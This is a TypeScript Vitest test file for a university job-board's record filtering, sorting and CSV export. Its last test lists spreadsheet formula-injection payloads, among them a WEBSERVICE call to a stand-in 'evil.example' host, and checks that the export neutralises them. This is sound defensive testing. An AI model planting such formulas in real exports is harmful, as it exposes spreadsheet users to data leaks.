import { describe, expect, it } from "vitest";

import { buildJobsCsv, filterPublishedJobs } from "@/lib/job-records";
import type { JobRecord } from "@/lib/db/types";

const jobs: JobRecord[] = [
  makeJob({
    id: "job_2026_na",
    positionName: "Assistant Professor in Information Systems",
    seasonSlug: "2026",
    university: "University of Minnesota",
    region: "North America",
    type: ["Assistant Professor"],
  }),
  makeJob({
    id: "job_2026_eu",
    positionName: "Lecturer in AI",
    seasonSlug: "2026",
    university: "European Business School",
    region: "Europe",
    type: ["Teaching Faculty"],
    tenureTrack: "non_tenure_track",
  }),
  makeJob({
    id: "job_2025",
    positionName: "Open Rank Professor",
    seasonSlug: "2025",
    university: "Example University",
    region: "North America",
    type: ["Assistant Professor", "Associate Professor"],
  }),
  makeJob({
    id: "job_pending",
    positionName: "Pending Professor",
    seasonSlug: "2026",
    status: "pending",
  }),
];

describe("public job records", () => {
  it("filters published jobs to one season before applying search filters", () => {
    expect(filterPublishedJobs(jobs, { seasonSlug: "2026", q: "professor" }).map((job) => job.id)).toEqual([
      "job_2026_na",
    ]);
  });

  it("filters season-scoped jobs by derived region and job type", () => {
    expect(
      filterPublishedJobs(jobs, {
        seasonSlug: "2026",
        regions: ["Europe"],
        types: ["Teaching Faculty"],
      }).map((job) => job.id),
    ).toEqual(["job_2026_eu"]);
  });

  it("filters season-scoped jobs by tenure track", () => {
    expect(
      filterPublishedJobs(jobs, {
        seasonSlug: "2026",
        tenureTracks: ["non_tenure_track"],
      }).map((job) => job.id),
    ).toEqual(["job_2026_eu"]);
  });

  it("sorts filtered sample records before callers apply pagination", () => {
    const sorted = filterPublishedJobs(
      [
        makeJob({ id: "unknown", postedOn: "", createdAt: "2026-07-01T00:00:00.000Z" }),
        makeJob({ id: "older", postedOn: "2026-06-01" }),
        makeJob({ id: "newer", postedOn: "2026-07-01" }),
      ],
      { sort: { key: "posted", direction: "desc" } },
    );

    expect(sorted.map((job) => job.id)).toEqual(["newer", "older", "unknown"]);
  });

  it("exports empty valid seasons as a CSV with headers", () => {
    expect(buildJobsCsv([])).toBe(
      [
        '"Position","University","School/Department","URL","Type","Tenure Track","Deadline","Deadline Is Priority","Region","Season","Job Posted","Application URL"',
      ].join("\n"),
    );
  });

  it("exports the deadline policy and application URL", () => {
    const csv = buildJobsCsv([
      makeJob({
        postedOn: "2026-04-15",
        deadlineIsPriority: true,
        applicationUrl: "https://apply.example.edu/jobs",
      }),
    ]);

    expect(csv.split("\n")[0]).toBe(
      '"Position","University","School/Department","URL","Type","Tenure Track","Deadline","Deadline Is Priority","Region","Season","Job Posted","Application URL"',
    );
    expect(csv.split("\n")[1]).toContain(',"true","North America",');
    expect(csv.split("\n")[1]).toMatch(
      /,"2026-04-15","https:\/\/apply\.example\.edu\/jobs"$/,
    );
  });

  it.each([
    "=2+2",
    "+SUM(1,2)",
    "-10+20",
    "@SUM(1,2)",
    "\tTAB-prefixed cell",
    "\rCR-prefixed cell",
    "\nLF-prefixed cell",
    " \t=WEBSERVICE(\"https://evil.example\")",
  ])("neutralizes spreadsheet formula payload %s", (positionName) => {
    const csv = buildJobsCsv([makeJob({ positionName })]);

    expect(csv).toContain(`"'${positionName.replaceAll('"', '""')}"`);
  });
});

function makeJob(overrides: Partial<JobRecord>): JobRecord {
  return {
    id: "job",
    slug: "job-slug",
    positionName: "Assistant Professor",
    university: "Example University",
    schoolDepartment: "Information Systems",
    url: "https://example.edu/jobs",
    applicationUrl: "",
    canonicalUrl: "https://example.edu/jobs",
    type: ["Assistant Professor"],
    tenureTrack: "tenure_track",
    deadline: "",
    deadlineIsPriority: false,
    postedOn: "",
    region: "North America",
    status: "published",
    source: "test",
    seasonId: "season_2026",
    seasonSlug: "2026",
    seasonName: "2026 Job Market",
    universityId: "university_1",
    submittedBy: null,
    submitterAnonymous: false,
    approvedBy: null,
    approvedAt: null,
    createdAt: "2026-05-01T00:00:00.000Z",
    updatedAt: "2026-05-01T00:00:00.000Z",
    ...overrides,
  };
}
